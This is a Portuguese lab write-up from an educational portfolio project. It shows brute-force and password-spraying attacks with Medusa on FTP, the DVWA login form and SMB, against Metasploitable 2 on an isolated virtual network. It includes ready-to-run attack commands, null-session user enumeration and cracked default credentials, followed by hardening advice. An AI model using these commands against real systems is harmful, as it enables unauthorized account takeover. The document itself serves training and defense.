# Simulação de Ataques de Força Bruta com Medusa e Kali Linux — Prevenção e Hardening

![Ambiente](https://img.shields.io/badge/Ambiente-VirtualBox%20Host--Only-blue)
![SO Auditor](https://img.shields.io/badge/Auditor-Kali%20Linux-557C94?logo=kalilinux&logoColor=white)
![Alvo Lab](https://img.shields.io/badge/Alvo-Metasploitable%202%20%7C%20DVWA-critical)
![Foco](https://img.shields.io/badge/Foco-Auditoria%20%26%20Defesa-success)

Projeto prático desenvolvido como desafio de portfólio na **DIO (Digital Innovation One)**. O objetivo deste repositório é documentar, em ambiente controlado e 100% isolado, como ocorrem ataques de **Força Bruta (*Brute Force*)** e **Pulverização de Senhas (*Password Spraying*)** utilizando o **Kali Linux** e a ferramenta **Medusa** contra serviços intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**), propondo controles técnicos concretos de **prevenção, detecção e mitigação (*Hardening*)**.

> **Aviso Legal e Ético:** Todo o conteúdo, comandos e arquivos deste repositório possuem finalidade **exclusivamente educacional e defensiva**. Os testes foram projetados para execução restrita em máquinas virtuais próprias conectadas em rede isolada (*Host-Only*), sem acesso externo. Nunca execute testes de auditoria ou força bruta contra sistemas sem autorização formal e expressa.

---

## Sumário

1. [Objetivos de Aprendizagem](#1-objetivos-de-aprendizagem)
2. [Estrutura do Repositório](#2-estrutura-do-repositório)
3. [Topologia e Configuração do Ambiente](#3-topologia-e-configuração-do-ambiente)
4. [Reconhecimento Inicial e Wordlists](#4-reconhecimento-inicial-e-wordlists)
5. [Cenário 1 — Força Bruta em Serviço FTP](#5-cenário-1--força-bruta-em-serviço-ftp)
6. [Cenário 2 — Automação em Formulário Web (DVWA)](#6-cenário-2--automação-em-formulário-web-dvwa)
7. [Cenário 3 — Enumeração e Password Spraying em SMB](#7-cenário-3--enumeração-e-password-spraying-em-smb)
8. [Medidas de Prevenção e Mitigação (Blue Team)](#8-medidas-de-prevenção-e-mitigação-blue-team)
9. [Conclusão e Reflexões](#9-conclusão-e-reflexões)
10. [Referências](#10-referências)

---

## 1. Objetivos de Aprendizagem

- Compreender na prática a mecânica de ataques de dicionário, força bruta e *password spraying* em serviços de rede (**FTP**, **HTTP/Web** e **SMB**);
- Utilizar o **Medusa**, **Nmap** e **Enum4linux** para auditoria de credenciais fracas em laboratório controlado;
- Distinguir o impacto operacional entre força bruta direcionada e *password spraying* frente a políticas de bloqueio de conta (*Account Lockout*);
- Implementar recomendações reais de mitigação (substituição de protocolos legados, **Fail2Ban**, endurecimento do **Samba**, *rate limiting* e **MFA**).

---

## 2. Estrutura do Repositório

```text
.
├── README.md                         # Documentação principal do projeto
├── wordlists/
│   ├── users.txt                     # Lista didática de usuários para testes de FTP/Web
│   ├── passwords.txt                 # Lista didática de senhas comuns/fracas de laboratório
│   └── smb_users.txt                 # Lista de usuários enumerados via SMB no Metasploitable 2
├── configs/
│   ├── fail2ban-jail.local           # Exemplo defensivo do Fail2Ban (FTP, Apache e Samba)
│   └── smb-hardening.conf            # Exemplo de hardening do smb.conf contra Null Sessions
├── docs/
│   └── guia-mitigacao-hardening.md   # Guia aprofundado de controles preventivos e detectivos
└── images/
    ├── topologia-laboratorio.svg     # Diagrama da topologia isolada Host-Only
    └── README.md                     # Guia para organização de capturas de tela opcionais
```

---

## 3. Topologia e Configuração do Ambiente

![Topologia do Laboratório](./images/topologia-laboratorio.svg)

### 3.1 Máquinas Virtuais (VirtualBox)

Para garantir isolamento total da rede doméstica e da Internet, ambas as VMs utilizam uma interface **Host-Only Adapter (`vboxnet0`)** sem gateway externo:

| Máquina Virtual | Papel | Sistema / Imagem | Endereço IP (Lab) | Credencial Padrão da VM |
| :--- | :--- | :--- | :--- | :--- |
| **Kali Linux** | Máquina Auditora | Kali Linux (64-bit) | `192.168.56.101` | `kali` / `kali` |
| **Metasploitable 2** | Alvo Vulnerável (FTP, DVWA, SMB) | Ubuntu 8.04 (Metasploitable) | `192.168.56.102` | `msfadmin` / `msfadmin` |

### 3.2 Passo a Passo de Configuração de Rede

1. No VirtualBox, acesse **Arquivo > Gerenciador de Rede** (*Tools > Network*) e crie/verifique a rede `vboxnet0` com faixa `192.168.56.1/24` e servidor DHCP habilitado.
2. Nas configurações de **ambas** as VMs (**Kali Linux** e **Metasploitable 2**):
   - Vá em **Rede > Adaptador 1**;
   - Selecione **Conectado a: Placa de Rede Exclusiva de Hospedeiro (*Host-Only Adapter*)** -> `vboxnet0`;
   - Desabilite adaptadores adicionais (NAT/Bridge) durante os testes para manter o laboratório isolado.
3. Verifique os endereços IP e a conectividade mútua:

```bash
# No Metasploitable 2 (descobrir IP atribuído)
ifconfig eth0

# No Kali Linux (verificar IP próprio e testar conectividade com o alvo)
ip -4 addr show eth0
ping -c 4 192.168.56.102
```

---

## 4. Reconhecimento Inicial e Wordlists

### 4.1 Varredura de Serviços com Nmap

Antes de qualquer auditoria de autenticação, identificamos quais portas e versões de serviços estão expostas no host alvo (`192.168.56.102`):

```bash
nmap -sV -p 21,80,139,445 192.168.56.102
```

**Saída esperada no laboratório:**

```text
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

### 4.2 Wordlists Didáticas Utilizadas

Para evitar tráfego excessivo ou travamento dos serviços da VM alvo, foram criadas *wordlists* enxutas em [`wordlists/`](./wordlists/):
- [`wordlists/users.txt`](./wordlists/users.txt): nomes de contas administrativas e de serviço comuns (`admin`, `user`, `msfadmin`, `postgres`, `service`, etc.);
- [`wordlists/passwords.txt`](./wordlists/passwords.txt): senhas fracas recorrentes e padrões de laboratório (`123456`, `password`, `admin`, `msfadmin`, `user`, etc.);
- [`wordlists/smb_users.txt`](./wordlists/smb_users.txt): lista filtrada a partir da enumeração real de usuários SMB no Cenário 3.

### 4.3 Principais Parâmetros do Medusa

| Parâmetro | Função no Medusa |
| :--- | :--- |
| `-h <IP>` | Define o host alvo único (ex.: `192.168.56.102`). |
| `-u <user>` / `-U <arquivo>` | Testa um usuário único (`-u`) ou uma lista de usuários (`-U`). |
| `-p <senha>` / `-P <arquivo>` | Testa uma senha única (`-p`) ou uma lista de senhas (`-P`). |
| `-M <módulo>` | Seleciona o módulo de serviço (`ftp`, `http`, `web-form`, `smbnt`, `ssh`). |
| `-m <opções>` | Passa parâmetros específicos ao módulo selecionado (ex.: formulário e cookies no `web-form`). |
| `-t <num>` | Número de conexões paralelas (*threads*) simultâneas. |
| `-f` / `-F` | `-f` interrompe a auditoria de um usuário ao achar a 1ª senha válida; `-F` para toda a execução na 1ª credencial descoberta. |

---

## 5. Cenário 1 — Força Bruta em Serviço FTP

### 5.1 Objetivo
Auditar o servidor **FTP (`vsftpd` na porta 21)** do Metasploitable 2 em busca de contas com credenciais fracas ou idênticas ao nome de usuário.

### 5.2 Execução com Medusa

No terminal do Kali Linux:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
```

**Trecho relevante do resultado esperado:**

```text
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: user Password: user [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: postgres Password: postgres [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: service Password: service [SUCCESS]
```

### 5.3 Validação de Acesso

Com uma das credenciais identificadas (`msfadmin:msfadmin`), validamos a autenticação diretamente via cliente FTP:

```bash
ftp 192.168.56.102
```

```text
Connected to 192.168.56.102.
220 (vsFTPd 2.3.4)
Name (192.168.56.102:kali): msfadmin
331 Please specify the password.
Password:
230 Login successful.
ftp> pwd
257 "/home/msfadmin"
ftp> bye
221 Goodbye.
```

> **Observação de Segurança:** Além de aceitar inúmeras tentativas sem bloqueio, o protocolo FTP transmite `USER` e `PASS` em **texto claro**, permitindo interceptação trivial em rede local (*sniffing*).

---

## 6. Cenário 2 — Automação em Formulário Web (DVWA)

### 6.1 Preparação do DVWA e Coleta de Sessão

O Metasploitable 2 já traz o **DVWA (Damn Vulnerable Web Application)** hospedado no Apache:

1. No navegador do Kali Linux, acesse `http://192.168.56.102/dvwa/` e autentique-se com a conta padrão do laboratório (`admin` / `password`).
2. No menu lateral, clique em **DVWA Security**, altere o nível para **`Low`** e clique em **Submit**.
3. Acesse a aba **Brute Force** (`http://192.168.56.102/dvwa/vulnerabilities/brute/`).
4. Pressione `F12` (DevTools) -> aba **Storage / Application > Cookies** (ou inspecione os cabeçalhos na aba **Network**) e anote o valor de `PHPSESSID`:
   - Exemplo: `PHPSESSID=d87a1c4f92e0b1a34567c89012ef34ab; security=low`
5. Inspecione o HTML do formulário de login e faça um teste com senha errada:
   - **Método usado pelo DVWA Brute Force (Low):** `GET` (os campos vão na query string: `?username=...&password=...&Login=Login`);
   - **Mensagem retornada em caso de falha:** `Username and/or password incorrect.`

### 6.2 Execução com o Módulo `web-form` do Medusa

Passamos ao módulo `web-form` o caminho do formulário (`FORM`), a string que indica falha de login (`DENY-SIGNAL`), os dados enviados (`DATA`) e o cookie de sessão autenticada (`COOKIE`):

```bash
medusa -h 192.168.56.102 \
  -u admin \
  -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m DATA:"username=^USER^&password=^PASS^&Login=Login" \
  -m METHOD:GET \
  -m COOKIE:"PHPSESSID=SEU_PHPSESSID_AQUI; security=low" \
  -t 4 -F
```

*(Substitua `SEU_PHPSESSID_AQUI` pelo identificador ativo da sua sessão no navegador).*

**Saída esperada:**

```text
ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

### 6.3 Validação de Acesso

Ao inserir `admin` e `password` na página `/dvwa/vulnerabilities/brute/`, a aplicação responde com:

> `Welcome to the password protected area admin`

Confirmando que a ausência de *rate limiting*, atraso progressivo, token anti-CSRF por tentativa e bloqueio temporário permitiu automatizar dezenas de requisições por segundo.

---

## 7. Cenário 3 — Enumeração e Password Spraying em SMB

### 7.1 Brute Force Clássico vs. Password Spraying

Em ambientes corporativos (Samba / Active Directory), políticas de **Account Lockout** bloqueiam uma conta após poucas tentativas seguidas (ex.: 5 senhas erradas bloqueiam o usuário).

- **Brute Force Clássico:** testa **centenas de senhas contra 1 único usuário** rapidamente -> gera bloqueio imediato e alertas ruidosos.
- **Password Spraying:** enumera previamente os usuários válidos e testa **apenas 1 senha comum por vez contra vários usuários**, mantendo-se abaixo do limiar de bloqueio de cada conta.

### 7.2 Etapa 1: Enumeração de Usuários SMB via Sessão Nula

O Samba do Metasploitable 2 permite conexões anônimas (*Null Session*), possibilitando listar contas locais do sistema sem credenciais:

```bash
# Opção 1: Utilizando enum4linux
enum4linux -U 192.168.56.102

# Opção 2: Utilizando script NSE do Nmap
nmap -p 445 --script smb-enum-users.nse 192.168.56.102
```

**Trecho da saída de enumeração:**

```text
index: 0x1002 RID: 0xbbc acb: 0x00000010 Account: msfadmin   Name: msfadmin
index: 0x1003 RID: 0xbbe acb: 0x00000010 Account: user       Name: just a user
index: 0x1004 RID: 0xbc0 acb: 0x00000010 Account: service    Name: (null)
index: 0x1005 RID: 0x454 acb: 0x00000010 Account: postgres   Name: PostgreSQL administrator
```

Os usuários válidos identificados são salvos em [`wordlists/smb_users.txt`](./wordlists/smb_users.txt).

### 7.3 Etapa 2: Executando Password Spraying no SMB com Medusa

Testamos **uma única senha candidata por rodada** (`-p`) contra a lista de usuários enumerados (`-U wordlists/smb_users.txt`) usando o módulo `smbnt`:

```bash
# Rodada 1: testando uma senha corporativa comum (ex.: password)
medusa -h 192.168.56.102 -U wordlists/smb_users.txt -p "password" -M smbnt -t 2

# Rodada 2: respeitando janela de tempo e testando outra senha candidata (ex.: user)
medusa -h 192.168.56.102 -U wordlists/smb_users.txt -p "user" -M smbnt -t 2

# Rodada 3: testando senha padrão de administração do ambiente (msfadmin)
medusa -h 192.168.56.102 -U wordlists/smb_users.txt -p "msfadmin" -M smbnt -t 2
```

**Saída esperada nas rodadas válidas:**

```text
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: user Password: user [SUCCESS]
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### 7.4 Etapa 3: Validação de Acesso ao SMB

Validamos a credencial descoberta listando os compartilhamentos disponíveis com `smbclient`:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

```text
Password for [WORKGROUP\msfadmin]:
        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
```

---

## 8. Medidas de Prevenção e Mitigação (Blue Team)

A exploração bem-sucedida nos três cenários decorre da combinação de **senhas fracas**, **ausência de limitação de tentativas** e **configurações permissivas de protocolo**. A tabela abaixo resume os controles recomendados:

| Vetor Auditado | Vulnerabilidade Explorada | Contramedidas e Hardening Recomendados |
| :--- | :--- | :--- |
| **FTP (Porta 21)** | Senhas fracas, tráfego em texto claro e ausência de bloqueio por falhas repetidas. | • Substituir FTP por **SFTP (SSH com chaves)** ou **FTPS (TLS)**.<br>• Desabilitar login anônimo (`anonymous_enable=NO`).<br>• Ativar **Fail2Ban** no serviço `vsftpd` ([`configs/fail2ban-jail.local`](./configs/fail2ban-jail.local)). |
| **Web / DVWA (Porta 80)** | Ausência de *rate limiting*, token anti-CSRF, atraso progressivo e MFA. | • Aplicar **Rate Limiting** por IP e por conta (WAF / Nginx).<br>• Implementar **MFA**, tokens anti-CSRF por tentativa e desafio CAPTCHA adaptativo.<br>• Adicionar atraso progressivo (*backoff*) e forçar **HTTPS (TLS 1.3)**. |
| **SMB (Porta 445)** | *Null Session* permitindo enumeração anônima de usuários + contas com senhas previsíveis. | • Bloquear sessões anônimas com `restrict anonymous = 2` ([`configs/smb-hardening.conf`](./configs/smb-hardening.conf)).<br>• Desativar **SMBv1** (`server min protocol = SMB2`) e exigir *SMB Signing*.<br>• Monitorar falhas distribuídas em múltiplos usuários no SIEM (*Password Spraying*). |

Para instruções detalhadas de implementação defensiva, consulte o documento complementar:
- [**Guia Completo de Mitigação e Hardening**](./docs/guia-mitigacao-hardening.md)

---

## 9. Conclusão e Reflexões

A prática em laboratório demonstra que ataques automatizados com ferramentas como o **Medusa** são extremamente eficazes quando encontram serviços sem controles de taxa de tentativas e contas protegidas apenas por senhas simples. Ao mesmo tempo, o cenário de **Password Spraying em SMB** evidencia que apenas configurar bloqueio de conta não basta: é indispensável **impedir a enumeração anônima de usuários**, exigir **senhas longas/complexas + MFA** e **correlacionar logs de autenticação** para detectar falhas pulverizadas na rede.

---

## 10. Referências

- [Kali Linux — Documentação Oficial](https://www.kali.org/docs/)
- [Medusa — Kali Tools Reference](https://www.kali.org/tools/medusa/)
- [DVWA — Damn Vulnerable Web Application (GitHub Oficial)](https://github.com/digininja/DVWA)
- [Nmap — Reference Guide Oficial](https://nmap.org/book/man.html)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
